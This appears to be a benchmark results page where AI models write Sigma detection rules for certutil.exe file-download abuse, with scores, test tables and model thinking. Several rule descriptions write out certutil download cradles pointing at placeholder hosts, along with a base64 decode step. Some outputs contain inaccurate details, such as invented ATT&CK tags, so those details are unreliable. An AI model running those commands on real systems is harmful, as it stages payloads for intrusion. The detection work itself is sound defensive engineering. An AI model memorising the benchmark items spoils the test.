  - https://attack.mitre.org/techniques/T1105/
author: Detection Engineering
date: 2025-01-01
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.defense_evasion
  - attack.t1140
logsource:
  category: process_creation
  product: windows
detection:
  selection_certutil:
    Image|endswith: '\certutil.exe'
  selection_flags:
    CommandLine|contains|all:
      - '-urlcache'
      - '-split'
      - '-f'
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
  condition: selection_certutil and selection_flags and selection_url
falsepositives:
  - Legitimate administrators or scripts using certutil to fetch files (e.g., CRL/OCSP checks, certificate chain downloads).
  - Software installers that invoke certutil for file retrieval.
level: medium
```

## Rule Walkthrough

| Section | Purpose |
|---|---|
| **logsource** | Targets Windows **process creation** events (e.g., from Sysmon Event ID 1 or `Microsoft-Windows-Sysmon/Operational`). |
| **selection_certutil** | Anchors on the process image ending with `certutil.exe` to avoid matching other binaries. |
| **selection_flags** | Requires **all three** classic download flags (`-urlcache`, `-split`, `-f`) to appear together in the command line — this is the canonical "download file" invocation pattern. |
| **selection_url** | Ensures a remote protocol (`http://`, `https://`, `ftp://`) is present, filtering out certutil uses that only inspect or install local certificates. |
| **condition** | All three selections must match (`AND` logic), reducing false positives from certutil's many other subcommands. |
| **MITRE tags** | Maps to **T1105** (Ingress Tool Transfer) under Command and Control, and **T1140** (Deobfuscate/Decode) under Defense Evasion — both commonly exercised when certutil fetches and decodes payloads. |

### Tuning Tips

- **Reduce false positives:** Add a filter for known-good parent processes (e.g., `ccmexec.exe` for SCCM) or known-good domains in the URL.
- **Broaden coverage:** If you also want to catch certutil's decode/usage (`-decode`, `-encode`, `-dump`) or its ability to run commands (`-ping`), create companion rules.
- **Enrichment:** Pipe the extracted URL into a network/DNS correlation rule to check whether the destination is newly observed or on a blocklist.
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…- attack.t1140 logsource:   category: process_creation   product: windows detection:   selecti…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil Download via URL Cache id: 8a3f1b2c-4d5…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…rom a remote URL using the   -urlcache, -split, and -f flags. This is a common…` | ✅ |
| 5 | `condition` | `condition: line` | `…'https://'       - 'ftp://'   condition: selection_certutil and selection_flags and selection_url falsepositives:   - Legitimate administ…` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/ author: Detection Engineering date: 20…` | ✅ |

</details>

<details><summary>effort off · run 1 · **score 1.00** (all) · 385 tokens · 1.95s</summary>

Output:

````markdown
```yaml
title: Certutil Download via URLCache
id: 8a3f1b2c-4d5e-6f7a-8b9c-0d1e2f3a4b5c
status: stable
description: >
  Detects certutil.exe being used to download files using the
  -urlcache -split -f flags, a common technique for payload retrieval
  by adversaries living off the land.
references:
  - https://attack.mitre.org/techniques/T1105/
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: Detection Engineering
date: 2025-01-01
tags:
  - attack.command_and_control
  - attack.ingress_tool_transfer
  - attack.t1105
logsource:
  category: process_creation
  product: windows
detection:
  selection_certutil:
    Image|endswith: '\certutil.exe'
  selection_urlcache:
    CommandLine|contains:
      - '-urlcache'
      - '-URLCache'
  selection_split:
    CommandLine|contains:
      - '-split'
      - '-Split'
  selection_f:
    CommandLine|contains:
      - ' -f '
      - '-f '
      - ' -f"'
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: selection_certutil and selection_urlcache and selection_split and selection_f and selection_url
falsepositives:
  - Legitimate administrators using certutil to download or cache files
  - Software installers that invoke certutil for certificate retrieval
level: medium
```
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…- attack.t1105 logsource:   category: process_creation   product: windows detection:   selecti…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil Download via URLCache id: 8a3f1b2c-4d5e…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…title: Certutil Download via URLCache id: 8a3f1b2c-4d5e-6f7a-8b9c-0d1e2f3a4b5…` | ✅ |
| 5 | `condition` | `condition: line` | `…http://'       - 'https://'   condition: selection_certutil and selection_urlcache and selection_split and selection_f and selection_url falsepositives:   - Le` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/   - https://lolbas-project.github.io/l…` | ✅ |

</details>

## M5 Pro 48 GB (oQ4e)

#### effort low · run 0 · **score 1.00** (all) · 1966 tokens · 20.65s

<details><summary>Model thinking (2816 chars)</summary>

````text
Write a Sigma rule for certutil abuse.

Include title, id, status, description, author, references, date, logsource (windows/process_creation or service), detection with selection certutil_image, selection_urlcache, condition, filter false positives, falsepositives, level, tags, fields.

Let me write a solid rule.

logsource: category: process_creation, product: windows, service: process_creation (or defender). detection: keyword-based on CommandLine since Image field may not exist in all; use both.

Condition: selection_certutil and selection_url and not filter_*

Let me produce.

Also mention tuning notes briefly. Keep one code block.

Sigma rule:

```yaml
title: Certutil.exe Download via URLCache
id: 8fb0f4a2-...
status: stable
description: |
  Detects certutil.exe invoked with -urlcache (or -urlcache -split -f / -verifyctl / -ping / -generate requests) to fetch a file from a remote URL...
references:
  - https://attack.mitre.org/techniques/T1105/
  - https://attack.mitre.org/techniques/T1140/
author: ...
date: 2024-...
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.t1140
  - attack.defense_evasion
  - attack.t1027  # maybe not
logsource:
  category: process_creation
  product: windows
detection:
  selection_image:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'   # hmm, original filename is 'CertUtil.exe'
  selection_download:
    CommandLine|contains:
      - '-urlcache'
      - '-split'
      - '-verifyctl'
      - '-f http'
      - '-urlsrv'
      - '-ping'
  condition: selection_image and selection_download
falsepositives:
  - Administrative / scripted certificate management (CRL fetching, AIA fetching, cert chain validation)
  - Software update or installers that call certutil to fetch a CRL or install a root certificate
level: medium
```

Careful: selection_download with -split alone could be too broad? -split is used with -urlcache mostly. Fine but maybe put -split as a modifier. Better: require -urlcache OR (-f and http). Let's structure:

selection_urlcache: CommandLine|contains: '-urlcache'
selection_url: CommandLine|contains: 'http'  (or 'https://')
selection_f: CommandLine|contains: '-f'

condition: selection_image and selection_urlcache and selection_url

plus a second branch for -urlsrv / -ping / -generate? Keep as separate selection for "other network subcommands".

Also false positive filter for certutil -decode/-encode? Not needed since we require urlcache.

Add fields.

Let me write final with two selections combined via `selection_download` containing list of keywords, and note tuning. Also handle case-insensitivity note (Sigma keyword matching is case-insensitive for most backends? Actually Sigma `contains` is case-insensitive in most parsers... it's implementation-dependent; mention).

Write it.
````

</details>

Output:

````markdown
## Sigma rule

```yaml
title: Certutil.exe Used To Download Files From A Remote URL
id: 7f0c1e94-3b5a-4d2e-9c81-6a5e2d7f4b10
status: stable
description: |
  Detects certutil.exe being abused as a LOLBin downloader. The classic pattern is
  "certutil -urlcache -split -f http://host/file.ext C:\path\file.ext", but any
  certutil network subcommand (-urlcache, -urlsrv, -ping, -generate with -crl/-aia,
  -urlcache -verifyctl) that references an http(s) location is considered suspicious.
  Certutil is signed by Microsoft, so it is frequently allowed by application control
  and often blends into normal EDR telemetry.
author: Detection Engineering (SOC)
date: 2024-11-18
modified: 2024-11-18
references:
  - https://attack.mitre.org/techniques/T1105/
  - https://attack.mitre.org/techniques/T1140/
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.ingress_tool_transfer
  - attack.t1105.001
  - attack.defense_evasion
  - attack.t1140
  - car.2021-04-003
logsource:
  category: process_creation
  product: windows
  service: process_creation
detection:
  # --- Identity: the binary must be certutil -------------------------------
  selection_certutil:
      Image|endswith: '\certutil.exe'
      # Fallback for telemetry that only ships OriginalFileName / ParentImage-less logs:
      # - OriginalFileName: 'CertUtil.exe'
  # --- Behaviour: a network/file-fetch subcommand --------------------------
  selection_urlcache:
      CommandLine|contains:
          - '-urlcache'
          - '-urlsrv'
          - '-urlcache -split'
          - '-verifyctl'
  selection_other_network:
      CommandLine|contains:
          - '-ping '
          - '-generate'
  # --- Payload: an http(s) location is referenced --------------------------
  selection_remote:
      CommandLine|contains:
          - 'http://'
          - 'https://'
          - '\\\'
      # '-f' (force overwrite) is the strongest single indicator when present
  selection_force:
      CommandLine|contains:
          - ' -f '
          - '-f http'
  # --- Noise reduction -----------------------------------------------------
  filter_known_good_paths:
      Image|contains:
          - '\Program Files\'
          - '\Program Files (x86)\'
      CommandLine|contains:
          - '-enterprise'
          - 'CRL'
  filter_ca_trust_refresh:
      CommandLine|contains:
          - '-generate'
          - '-enterprise'
          - 'sync'
  condition: selection_certutil and (selection_urlcache or selection_other_network) and selection_remote
falsepositives:
  - Certificate/CRL/AIA fetching by admins, CA scripts, or AD CS tooling (certutil -enterprise, CRL refresh)
  - Installers or updaters that pull a root certificate or revocation list over HTTP
  - PKI / Exchange / IIS health-check scripts calling certutil -url or -verifyctl
  - Software distribution agents reusing a certutil wrapper for downloads
level: medium
fields:
  - UTCTime
  - ComputerName
  - UserName
  - Image
  - ParentImage
  - ParentCommandLine
  - CommandLine
  - TargetFilename
  - Hashes
  - OriginalFileName
```

## Tuning notes

- **Condition logic**: `selection_certutil` is required so the rule never fires on other binaries that merely mention `-urlcache`; the second clause requires *either* a cache/URL subcommand *or* another network subcommand, and the third clause requires an actual remote reference so pure crypto operations (`-dump`, `-decode`, `-verify`) stay quiet.
- **`-split` alone is intentionally not a trigger** — it is a modifier for `-urlcache`, and matching it standalone produces duplicates without adding fidelity.
- **Case sensitivity**: `contains` is case-insensitive on most backends (Elastic query_string, Splunk `cidr`/wildcard, Sentinel `contains`), but if your parser is case-sensitive add `-URLCACHE`/`-UrlCache` variants or normalise with `|lowercase` where supported.
- **Escalation path**: promote to `high` when combined with a suspicious parent (`winword.exe`, `excel.exe`, `wscript.exe`, `mshta.exe`, `powershell.exe`, `services.exe` with a non-standard service) or when `TargetFilename` lands in `\AppData\`, `\Temp\`, `\ProgramData\`, or a user profile root.
- **Related rules worth pairing**: `certutil -decode` (T1140 decoding a base64 payload dropped earlier) and `certutil` spawning from Office (`-urlcache` chained with `cmd.exe /c`), since the download and the decode often occur as two separate process events.
- **Coverage gaps**: Sysmon Event ID 1 only. For network confirmation, join with Event ID 22 (DNS) or firewall/proxy telemetry to verify the URL was actually fetched — useful for separating successful downloads from blocked ones.
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…car.2021-04-003 logsource:   category: process_creation   product: windows   service: process_c…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil.exe Used To Download Files From A Remot…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…assic pattern is   "certutil -urlcache -split -f http://host/file.ext C:\path\…` | ✅ |
| 5 | `condition` | `condition: line` | `…erprise'           - 'sync'   condition: selection_certutil and (selection_urlcache or selection_other_network) and selection_remote falsepositives:   - Certif` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/   - https://attack.mitre.org/technique…` | ✅ |

<details><summary>effort low · run 1 · **score 1.00** (all) · 521 tokens · 4.85s</summary>

<details><summary>Model thinking (34 chars)</summary>

````text
Simple task, write the Sigma rule.
````

</details>

Output:

````markdown
```yaml
title: Certutil Download via URL Cache
id: 8f6b1a2c-3d4e-5f60-7a8b-9c0d1e2f3a4b
status: stable
description: >
  Detects certutil.exe being used with -urlcache (often combined with -split and -f)
  to download files from remote URLs, a common LOLBin technique for staging payloads.
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: Detection Engineering
date: 2024-01-01
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.defense_evasion
  - attack.t1140
logsource:
  category: process_creation
  product: windows
detection:
  selection_certutil:
    Image|endswith: '\certutil.exe'
  selection_urlcache:
    CommandLine|contains:
      - '-urlcache'
      - '-urlcache'
      - '-URLCACHE'
  selection_split:
    CommandLine|contains:
      - '-split'
      - '-SPLIT'
  selection_f:
    CommandLine|contains:
      - '-f'
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
      - 'ftp://'
  condition: selection_certutil and selection_urlcache and selection_url
falsepositives:
  - Legitimate certificate checks, CRL/OCSP downloads, or admin scripts using certutil
  - Software update or installers fetching files via certutil
level: medium
```

Notes:
- `condition` requires certutil + `-urlcache` + a URL scheme; the `-split`/`-f` selections are included for reference and can be added to the condition (e.g. `and selection_split and selection_f`) for higher fidelity at the cost of missing variants.
- If you have Sysmon EDR telemetry with `OriginalFileName`, add `OriginalFileName: 'CertUtil.exe'` to guard against renamed copies.
- Consider a separate high-fidelity alert when the parent process is `w3wp.exe`, `excel.exe`, `winword.exe`, or `cmd.exe` spawned by Office.
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…- attack.t1140 logsource:   category: process_creation   product: windows detection:   selecti…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil Download via URL Cache id: 8f6b1a2c-3d4…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…certutil.exe being used with -urlcache (often combined with -split and -f)   t…` | ✅ |
| 5 | `condition` | `condition: line` | `…'https://'       - 'ftp://'   condition: selection_certutil and selection_urlcache and selection_url falsepositives:   - Legitimate certific…` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…ttack.command_and_control   - attack.t1105   - attack.defense_evasion   - attack.t…` | ✅ |

</details>

<details><summary>effort high · run 0 · **score 1.00** (all) · 4665 tokens · 41.67s</summary>

<details><summary>Model thinking (12319 chars)</summary>

````text
The user wants a Sigma rule for certutil.exe abuse. Let me write a proper, well-formed Sigma rule.

Key elements:
- title
- id (UUID)
- status: stable
- description
- references (optional but nice)
- author, date, modified
- logsource: product: windows, service: sysmon, category: process_creation
- detection:
  - selection with Image|endswith: '\certutil.exe' and ParentImage / CommandLine containing -urlcache, -split, -f, -urlcache, -encode, -decode, -ping, -verify
  - filter for benign things maybe
  - condition: selection and not filter
- falsepositives
- level
- tags with MITRE ATT&CK: attack.t1105, attack.t1140 (for -decode), maybe attack.t1197 (BITSJobs / certutil -urlcache)

Let me include a couple of selections: one for download (urlcache/split/f), one for decode (base64 payload deobfuscation), and condition: selection_download or selection_decode, plus filters.

Also mention field names: Image, ParentImage, CommandLine. Use `|endswith` and `|contains`.

Let me be careful with Sigma syntax:

```yaml
title: Suspicious Certutil.exe Activity - File Download and Decode
id: 8f5f0a3c-...
status: stable
description: |
  Detects ...
references:
  - https://attack.mitre.org/techniques/T1105/
author: ...
date: 2024-...
modified: ...
logsource:
  category: process_creation
  product: windows
  service: sysmon  # or definition
detection:
  selection_certutil:
    Image|endswith: '\certutil.exe'
  selection_download:
    CommandLine|contains|all:
      - '-urlcache'
      - '-split'
      - '-f'
  ...
```

Careful: `CommandLine|contains|all` with `-f` would also match `-f` inside other args, but fine. Actually a subtlety: `-f` contains matching would match "-f" in any string containing "-f" like "-force"? certutil doesn't have -force. But it could match inside a URL. It's fine, but I could make the download selection just require `-urlcache` plus a URL scheme.

Better approach: selection_urlcache: CommandLine|contains: '-urlcache'; and also a separate one for `-verifyctl`? Let's do:

```
selection_download:
  CommandLine|contains:
    - '-urlcache'
    - '-urlcat'
    - '-generate'  # hmm
```

Actually let's structure:

```yaml
detection:
  selection_image:
      Image|endswith: '\certutil.exe'
  selection_download:
      CommandLine|contains:
          - '-urlcache'
          - '-urlcat'
          - '-ping'
  selection_decode:
      CommandLine|contains:
          - '-decode'
          - '-decodehex'
  selection_url:
      CommandLine|re: '(?i)\b(https?|ftp)://'
  filter_benign:
      ParentImage|endswith:
          - '\cmd.exe'  # no, that's not benign
```

Hmm. Let me think about false positives: certutil -urlcache is used by Windows Update / some installers, and `certutil -verify` by crypto API checks, `certutil -dump`/`-store` by admins. Also `certutil -ping` used by AD CS. Also `certutil -urlcache` used by SCCM? Also `ccc`? A common filter: CommandLine contains 'config' or 'enterprise'... Actually a well-known benign usage: `certutil -urlcache * delete` (cache clearing), and `certutil -enterprise`, and `certutil -pulse` used by AD CS.

Let me write filters:
- filter_cache_delete: CommandLine|contains: '-urlcache' and CommandLine|endswith: 'delete' — hmm, `contains` + `endswith` in the same selection works (AND).
- filter_admin: ParentImage contains 'powershell' — no.

I'll keep filters modest and documented.

Also add a note about Sysmon EventID 1 and that -urlcache -split -f writes to disk.

Let me include `EventID: 1` in logsource? Sigma convention: logsource with category: process_creation, product: windows, service: sysmon (or definition: 'windows/sysmon'). Modern Sigma uses `service: sysmon` still valid, or `definition`. I'll use `service: sysmon` and mention it's for Sysmon Event ID 1 / also works with other process creation sources.

Let me produce a clean rule with a single code block, plus brief notes after (the user asked for one code block; notes outside are fine).

Also include `tags` with:
- attack.t1105 (Ingress Tool Transfer)
- attack.t1140 (Deobfuscate/Decode File or Information)
- attack.t1197 (BITS Jobs) — certutil -urlcache uses BITS? Actually certutil -urlcache uses URL download via WinHTTP; T1197 is BITS. Many map certutil to T1197 too. I'll include T1105 and T1140 primarily, and mention T1197 optionally. Let's include attack.t1105, attack.t1140, attack.t1197? Hmm, keep it defensible: T1105 and T1140. Also maybe attack.defense_evasion? certutil -decode is T1140 (also T1027 for obfuscation). I'll add attack.t1027? Not really — decoding a base64 file is T1140.

Tags:
- attack.execution? no
- attack.t1105
- attack.t1140
- attack.t1197 (optional)

I'll include:
```
tags:
  - attack.command_and_control  # no
```
T1105 is under Command and Control tactic. T1140 is Defense Evasion. So:
```
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.defense_evasion
  - attack.t1140
  - attack.t1197
```

Let me write the final YAML. Use a realistic UUID.

Also add `related` or `falsepositives` list.

Let me write it:

```yaml
title: Certutil.exe Download or Decode Activity
id: 6c1f6a5e-9f2d-4d7a-b0d3-8f0a2c4e91ab
status: stable
description: >
  Detects certutil.exe being used to fetch remote content over HTTP(S)/FTP
  (-urlcache, -urlcat, -ping, -verify with -split/-f) or to base64/hex decode a
  file (-decode, -decodehex), which is the classic "LOLBIN" pattern used to drop
  a second-stage payload, deobfuscate an embedded script, or pull a tool from
  external infrastructure.
references:
  - https://attack.mitre.org/techniques/T1105/
  - https://attack.mitre.org/techniques/T1140/
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: Jane Doe (SOC Detection Engineering)
date: 2025-01-14
modified: 2025-01-14
logsource:
  category: process_creation
  product: windows
  service: sysmon
detection:
  selection_certutil:
      Image|endswith: '\certutil.exe'
  selection_download:
      CommandLine|contains:
          - '-urlcache'
          - '-urlcat'
          - '-ping'
          - '-urlretrieval'   # hmm not a real flag
```

Real certutil flags: `-urlcache`, `-urlcat`, `-ping`, `-urlretrieval`? Actually there is `-urlretrieval` in newer Windows (certutil -urlretrieval for fetching CRL?). Hmm. There's `-generate`, `-parse`, `-dump`, `-store`, `-view`, `-verify`, `-ping`, `-urlcache`, `-urlcat`, `-decode`, `-encode`, `-decodehex`, `-encodehex`, `-hashfile`, `-sign`, `-split`, `-reservelist`, `-pulse`, `-pulseupdate`, `-sync`? Let me not over-claim; use `-urlcache`, `-urlcat`, `-ping`, and `-verify` combined with `-urlcache`? I'll keep `-urlcache`, `-urlcat`, `-ping`.

Also add selection for `-split` + `-f` combos? The -urlcache already implies. But some rules detect `-split` alone. I'll add a selection_download_args requiring -urlcache AND (-split or -f) as a higher-fidelity sub-selection? Simpler: single download selection with -urlcache/-urlcat/-ping, and a separate selection for the classic full chain to raise level? Keep it simple: one detection, condition = certutil AND (download OR decode) AND NOT filter.

Filters:
```
  filter_cache_delete:
      CommandLine|contains: '-urlcache'
      CommandLine|endswith: 'delete'
  filter_no_commandline:
      CommandLine: null
  filter_benign_parent:
      ParentImage|endswith:
        - '\svchost.exe'  # hmm, certutil called from svchost? not typical
```

Common benign: `certutil -urlcache * delete` run by scripts clearing cache; `certutil -enterprise`? Also `certutil -urlcache` invoked by "Windows Error Reporting"? Also `certutil -decode` used by admins.

Another known FP: `certutil -urlcache -split -f` used by Microsoft Office/ADCS in `C:\Windows\System32\certutil.exe` with URL to crl.microsoft.com — that's still suspicious-ish but benign. Filter on CommandLine|contains 'crl.microsoft.com' or 'ocsp' maybe. I'll add a filter for known MS URLs? That could hide real TTPs. I'll include it as commented-out or a documented filter. Let's include `filter_ms_urls` with CommandLine|contains: 'crl.microsoft.com' — hmm, actually attackers use those too. I'll leave it in with a comment noting it can be removed.

Also add `filter_short_cmdline`? Not needed.

Also add a note about `-encode` (T1140 reverse / collection) — I'll add selection_encode as a separate lower-signal one? Maybe include it but note. Let's keep the rule focused: download + decode, and mention encode in description/notes.

Let me also consider `OriginalFileName` for masquerading: `OriginalFileName: 'Certutil.exe'`? Not needed.

Also add `ParentCommandLine` filter for cmd from interactive? no.

I'll write final YAML with comments.

Also I should mention testing/tuning notes after the block briefly. The user asked for one code block — I'll give one block and a short bullet list of notes.

Let me finalize the YAML carefully with correct indentation (2 spaces, keys at top-level unindented, detection sub-keys indented 2, selection names indented 4, fields indented 6).

Final:

```yaml
title: Certutil.exe Remote File Download or Base64 Decode
id: 4b7f2c9a-1d63-4e08-9c5f-2a7d3e6b8f10
status: stable
description: |
  Detects certutil.exe being abused as a LOLBin to transfer files from a remote
  host (-urlcache / -urlcat / -ping, typically with -split -f http[s]://...) or to
  decode a base64/hex encoded file (-decode / -decodehex). This covers the classic
  "certutil -urlcache -split -f http://x/payload.exe C:\Users\...\payload.exe"
  download cradle as well as "certutil -decode encoded.txt out.ps1" deobfuscation
  used to materialise a second-stage payload.
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
  - https://attack.mitre.org/techniques/T1105/
  - https://attack.mitre.org/techniques/T1140/
author: Detection Engineering
date: 2025-01-14
modified: 2025-01-14
logsource:
  category: process_creation
  product: windows
  service: sysmon   # Sysmon EventID 1; also works with any process_creation source
detection:
  selection_certutil:
      Image|endswith: '\certutil.exe'
  selection_download:
      CommandLine|contains:
          - '-urlcache'
          - '-urlcat'
          - '-ping'
  selection_decode:
      CommandLine|contains:
          - '-decode'
          - '-decodehex'
  selection_remote_url:
      CommandLine|re: '(?i)\b(https?|ftp)://'
  filter_cache_purge:
      CommandLine|contains: '-urlcache'
      CommandLine|endswith: 'delete'
  filter_ms_crl:
      CommandLine|contains:
          - 'crl.microsoft.com'
          - 'ocsp.digicert.com'
  condition: selection_certutil and (selection_download or selection_decode) and not (filter_cache_purge or filter_ms_crl)
```

Hmm — `selection_remote_url` is defined but unused in condition. Either use it or drop it. I could use it as an optional "and selection_remote_url" but then -ping without URL wouldn't fire. Better: drop it or use in condition as part of a "high fidelity" variant. I'll drop it to keep clean, or keep it and reference in a comment. Let me instead include it and use it in the condition for download only? Condition complexity grows. I'll just remove it and mention in notes that you can add a URL regex modifier.

Actually, I could keep it and make the condition:
`selection_certutil and (selection_download or selection_decode) and not filter`
and add a commented line showing how to require a URL. Good.

Note: `CommandLine|endswith: 'delete'` — certutil -urlcache * delete. Fine.

Also note `-f` flag: maybe add to selection_download as a boost? I'll mention in notes.

Also `filter_ms_crl` — hmm, `crl.microsoft.com` appears in benign CRL fetches. Good.

Add `falsepositives`, `level: medium`, `tags`.

Level: medium is reasonable (certutil is rare in normal envs but has benign admin uses). I'll use `level: medium`.

Tags:
```
tags:
  - attack.command_and_control
  - attack.t1105
  - attack.t1197
  - attack.defense_evasion
  - attack.t1140
  - attack.t1027
  - car.2021-04-002  # maybe skip
```
I'll include attack.t1105, attack.t1140, attack.t1197 and tactics. Maybe also `attack.t1105` primary. Include `attack.t1027`? certutil -decode of a base64 blob → T1140; the obfuscation itself is T1102/T1027. I'll leave t1027 out to avoid noise... Actually many mappings include certutil -decode under T1140 only. Keep t1105, t1140, t1197.

Also add `fields`? Not needed.

Write it out.
````

</details>

Output:

````markdown
```yaml
title: Certutil.exe Remote File Download or Base64/Hex Decode
id: 4b7f2c9a-1d63-4e08-9c5f-2a7d3e6b8f10
status: stable
description: |
    Detects certutil.exe being abused as a Windows LOLBin to transfer content from a
    remote host (-urlcache / -urlcat / -ping, typically combined with -split -f
    http[s]://...) or to decode an encoded file (-decode / -decodehex).

    Covers the classic download cradle:
      certutil.exe -urlcache -split -f http://<IP>/payload.exe %TEMP%\p.exe
    and the deobfuscation pattern:
      certutil.exe -decode C:\Windows\Temp\b64.txt C:\Windows\Temp\stage.ps1

    Certutil is a certificate utility with no business need in most environments, so
    outbound HTTP fetches and file decoding are high-signal, low-noise TTPs.
references:
    - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
    - https://attack.mitre.org/techniques/T1105/
    - https://attack.mitre.org/techniques/T1140/
    - https://attack.mitre.org/techniques/T1197/
author: SOC Detection Engineering
date: 2025-01-14
modified: 2025-01-14
logsource:
    category: process_creation
    product: windows
    service: sysmon          # Sysmon EventID 1; also valid for any process_creation source
detection:
    selection_certutil:
        Image|endswith: '\certutil.exe'
    selection_download:
        CommandLine|contains:
            - '-urlcache'
            - '-urlcat'
            - '-ping'
    selection_decode:
        CommandLine|contains:
            - '-decode'
            - '-decodehex'
    # Optional fidelity boost: require a remote URL in the command line.
    # selection_remote_url:
    #     CommandLine|re: '(?i)\b(https?|ftp)://'
    filter_cache_purge:
        # "certutil -urlcache * delete" - routine cache maintenance by scripts/GPO
        CommandLine|contains: '-urlcache'
        CommandLine|endswith: 'delete'
    filter_ms_crl:
        # Benign ADCS / CRL & OCSP fetching by the platform itself
        CommandLine|contains:
            - 'crl.microsoft.com'
            - 'ocsp.digicert.com'
    condition: selection_certutil and (selection_download or selection_decode) and not (filter_cache_purge or filter_ms_crl)
falsepositives:
    - Administrators running certutil manually for cert/CRL inspection or file encoding
    - Software installers and legacy scripts using certutil to fetch updates or resources
    - AD CS / PKI maintenance tasks and certificate enrollment troubleshooting
    - Security tooling or EDR performing base64/hex decoding of captured artifacts
level: medium
tags:
    - attack.command_and_control
    - attack.t1105
    - attack.t1197
    - attack.defense_evasion
    - attack.t1140
```

**Tuning / deployment notes**

- **Coverage:** `selection_download` catches the `-urlcache -split -f <url> <output>` pattern; `selection_decode` catches the `-decode`/`-decodehex` second-stage materialisation. If you want to alert on encoding too (exfil/collection), add a `selection_encode` with `-encode`/`-encodehex` and OR it into the condition.
- **Fidelity:** uncomment `selection_remote_url` and add `and selection_remote_url` to the condition to suppress local-only certutil invocations.
- **Escalation:** consider a second, higher-severity rule when `certutil.exe` is spawned by an unusual parent (`winword.exe`, `excel.exe`, `wscript.exe`, `powershell.exe`, `mshta.exe`, `services.exe` from a non-standard path) or when the child process it writes is subsequently executed — that parentage is what usually turns a `medium` into a `high`.
- **Masquerading:** add a companion check on `Image|startswith: 'C:\Windows\Temp\'` or `OriginalFileName` mismatch to catch `certutil` copies outside `%System32%`.
- **Data source:** requires command-line capture (Sysmon EID 1 with `-CommandLine`, or `Microsoft-Windows-Sysmon`/`Security` 4688 with command-line auditing enabled). Without command lines this rule will not fire.
````

Test cases (6/6 passed):

| # | Input | Expected | Actual | Result |
|---:|---|---|---|---|
| 1 | `YAML` | `valid YAML mapping` | `parses` | ✅ |
| 2 | `logsource` | `category: process_creation / product: windows` | `…ed: 2025-01-14 logsource:     category: process_creation     product: windows     service: sysmo…` | ✅ |
| 3 | `certutil` | `matches certutil` | `…title: Certutil.exe Remote File Download or Base64/Hex…` | ✅ |
| 4 | `urlcache` | `matches -urlcache` | `…tent from a     remote host (-urlcache / -urlcat / -ping, typically combined w…` | ✅ |
| 5 | `condition` | `condition: line` | `…- 'ocsp.digicert.com'     condition: selection_certutil and (selection_download or selection_decode) and not (filter_cache_purge or filter_ms_crl) falsepositiv` | ✅ |
| 6 | `ATT&CK tag` | `attack.t1105` | `…//attack.mitre.org/techniques/T1105/     - https://attack.mitre.org/techniq…` | ✅ |

</details>

<details><summary>effort high · run 1 · **score 1.00** (all) · 3470 tokens · 32.13s</summary>

<details><summary>Model thinking (9236 chars)</summary>

````text
We need a Sigma rule detecting certutil.exe abuse for downloading files. Include title, id, status, description, logsource, detection with condition, falsepositives, level, MITRE ATT&CK tags.

Let me write a good rule. Use logsource: category: process_creation, product: windows, service: winlogbeat or defender. Common: 

```yaml
logsource:
    category: process_creation
    product: windows
detection:
    selection_img:
        - Image|endswith: '\certutil.exe'
        - OriginalFileName: 'CertUtil.exe'
    selection_cli:
        - CommandLine|contains|all:
            - '-urlcache'
            - '-split'
            - '-f'
        ...
```

Better to handle both `-urlcache` variants and `verifyctl`? Also certutil -urlcache -f -split. Also `certutil -urlcache -decode` for decoding. Also `certutil -ping`? Let's focus on download: -urlcache with -split -f, and also `-urlcache` with `http`. Also mention `certutil.exe -urlcache` in various orders.

Let's write:

```yaml
title: Certutil Download via URLcache
id: 8fb0f4a2-...
status: stable (or test)
description: |
  Detects certutil.exe being used to download files from a remote URL using the
  -urlcache switch (typically combined with -split and -f), a common LOLBin technique
  for staging payloads...
references:
  - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
author: ...
date: ...
tags:
  - attack.initial-access
  - attack.t1105
  - attack.command-and-scripting-translator? 
logsource:
    category: process_creation
    product: windows
detection:
    selection_certutil:
        - Image|endswith: '\certutil.exe'
        - OriginalFileName: 'CertUtil.exe'
    selection_urlcache:
        CommandLine|contains:
            - '-urlcache'
